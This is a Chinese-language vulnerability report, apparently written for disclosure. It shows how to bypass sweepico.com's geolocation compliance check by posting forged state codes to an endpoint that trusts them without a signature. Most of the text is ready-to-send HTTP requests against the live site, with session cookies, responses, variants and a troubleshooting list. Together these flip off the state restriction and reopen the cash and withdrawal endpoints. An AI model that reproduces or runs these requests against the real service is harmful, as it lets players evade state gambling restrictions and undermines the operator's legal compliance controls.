# sweepico.com geoComply 预检结果未签名校验 → 自报州码伪造 → 绕过州限制与 only-coins 现金合规墙

## 一、机制

sweepico 前端（Nuxt SPA）在登录等时机做 GeoComply 预检，然后把**预检结果原样交给自己的后端**：

```
/_nuxt/<chunk>.js  performPreCheck():
    createPrecheckClient(...).check(res => {
        POST /rest/geo-comply/pre-check/   body = { ...res, trigger }
    })
```

后端 `/rest/geo-comply/pre-check/` **不校验任何签名**（没有 HMAC、没有 txn_id 回查、没有把 precheckSkey 当签名密钥用来验 body），
只用 body 里的 `user_country_code / user_state_code / operating_country_code / operating_state_code`
计算 `access` 与 `onlyCoinsMode`，并且把结果**粘滞在服务端会话**（同一 PHPSESSID 后续请求按此判定）。

`precheckSkey` 的真实身份：它是明文发给 GeoComply 预检 API 的**客户端凭据**，可在首页 `__NUXT__` 的
`precheckSkey` 字段读到，也直接出现在 SDK 请求体里 —— 不是签名密钥。

### SDK 侧证据（Playwright 实跑 gc-html5.js）

```
createPrecheckClient()
  .setServiceUrl('https://precheck-es.geocomply.com')
  .setApiKey('SweepicoUSProd')
  .setSecretKey('<REDACTED: 首页 __NUXT__ 的 precheckSkey>')
  .check(cb)
```

抓到的请求（无任何签名字段）：

```
POST https://precheck-es.geocomply.com/pre-check/location
Content-Type: application/json

{"user_id":"","akey":"SweepicoUSProd","skey":"<REDACTED>","config_ver":"1","solution":"html",
 "coordinates":{...},"device_uuid":"...","req_id":"..."}
```

真实预检对我们这条出口的回显：

```json
{"ip_source":1,"operating_country_code":"US","operating_state_code":"NV",
 "user_country_code":"US","user_state_code":"CA","user_state_name":"California",
 "req_id":"6D56D34B-...","txn_id":"01A1CAA1-..."}
```

即真实判定会落在 only-coins 禁用态（NV/CA），所以「客户端自报 TX」确为绕过。

## 二、复现

前置：任意已登录玩家账号（自注册即可），Cookie `PHPSESSID=<REDACTED>`。建议 `--noproxy '*'`。

### 1) 伪造受限州 CA → only-coins 打开

```http
POST /rest/geo-comply/pre-check/ HTTP/2
Host: sweepico.com
Cookie: PHPSESSID=<REDACTED>
Content-Type: application/json

{"user_country_code":"US","user_state_code":"CA","operating_country_code":"US","operating_state_code":"CA","trigger":"LOGIN"}
```

```json
HTTP 200
{"success":true,"statusCode":200,"data":{"access":true,
 "onlyCoinsMode":{"enabled":true,"cashRegistryDisabled":true},"geolocateIn":86500}}
```

### 2) 确认该墙真实拦死现金/提现

```http
POST /rest/cash/output/methods/ HTTP/2
Cookie: PHPSESSID=<REDACTED>
Content-Type: application/json

{}
```

```
HTTP 400   (响应体 size=0)
```

```http
POST /rest/payments/withdraw-apt-pay/ HTTP/2
Cookie: PHPSESSID=<REDACTED>
Content-Type: application/json

{}
```

```
HTTP 400   (响应体 size=0)
```

### 3) 同会话伪造开放州 TX → 墙被关掉

```http
POST /rest/geo-comply/pre-check/ HTTP/2
Cookie: PHPSESSID=<REDACTED>
Content-Type: application/json

{"user_country_code":"US","user_state_code":"TX","operating_country_code":"US","operating_state_code":"TX","trigger":"LOGIN"}
```

```json
HTTP 200
{"success":true,"data":{"access":true,
 "onlyCoinsMode":{"enabled":false,"cashRegistryDisabled":false},"geolocateIn":86500}}
```

### 4) 现金接口恢复

```http
POST /rest/cash/output/methods/ HTTP/2
Cookie: PHPSESSID=<REDACTED>
Content-Type: application/json

{}
```

```json
HTTP 200
{"success":true,"data":{"items":[{"id":99,"text":"Push-to-Card"},{"id":101,"text":"..."},{"id":66,"text":"..."}],
 "redeemLimit":0}}
```

```http
POST /rest/payments/withdraw-apt-pay/ HTTP/2
Cookie: PHPSESSID=<REDACTED>
Content-Type: application/json

{}
```

```json
HTTP 200
{"success":false,"message":"Identity not found"}
```

## 三、判据

- 同一会话、仅改 body 州码 → `onlyCoinsMode` 翻转、现金接口 400 ⇄ 200，即为成立。
- 变体表：`NY → access:false`、`GB → access:false`、`TX → access:true`、`CA → onlyCoins:true`。
- 两个独立账号复现即排除账号/状态偶发。

## 四、影响边界（不要写成资金成功）

绕过 geo 墙后现金接口可调，但**提现仍未成功**：

- `/rest/payments/withdraw-apt-pay/` → `{"success":false,"message":"Identity not found"}`（KYC 身份门禁）
- `/rest/cash/output/methods/` → `redeemLimit: 0`（可提额度为零）

因此本漏洞是**合规/地域风控绕过**（medium），不是直接资金损失。要打到出金还需另解 KYC + 额度，二者均未被本链突破。

## 五、失败常见原因

1. 未带有效登录 Cookie（401/403）。
2. 会话未复用：判定粘滞在服务端会话，换 PHPSESSID 必须重新伪造。
3. 只改了 `user_state_code` 没改 `operating_state_code`（或反之），后端可能取另一个字段判定，导致翻转失败 —— 四个字段一起改。
4. 绕过墙后提现失败 ≠ 漏洞失效：那是 KYC（Identity not found）/ redeemLimit=0。
5. 站方若改为服务端向 GeoComply 回查 `txn_id` 或对 body 加 HMAC，则本条失效。

## 六、旁证

`POST /rest/restriction/player/geo/check/` 完全采信客户端经纬度：TX=true，NY/WA/UK=false，0/0→422。
同属"地理判定下沉到客户端"的一类问题。
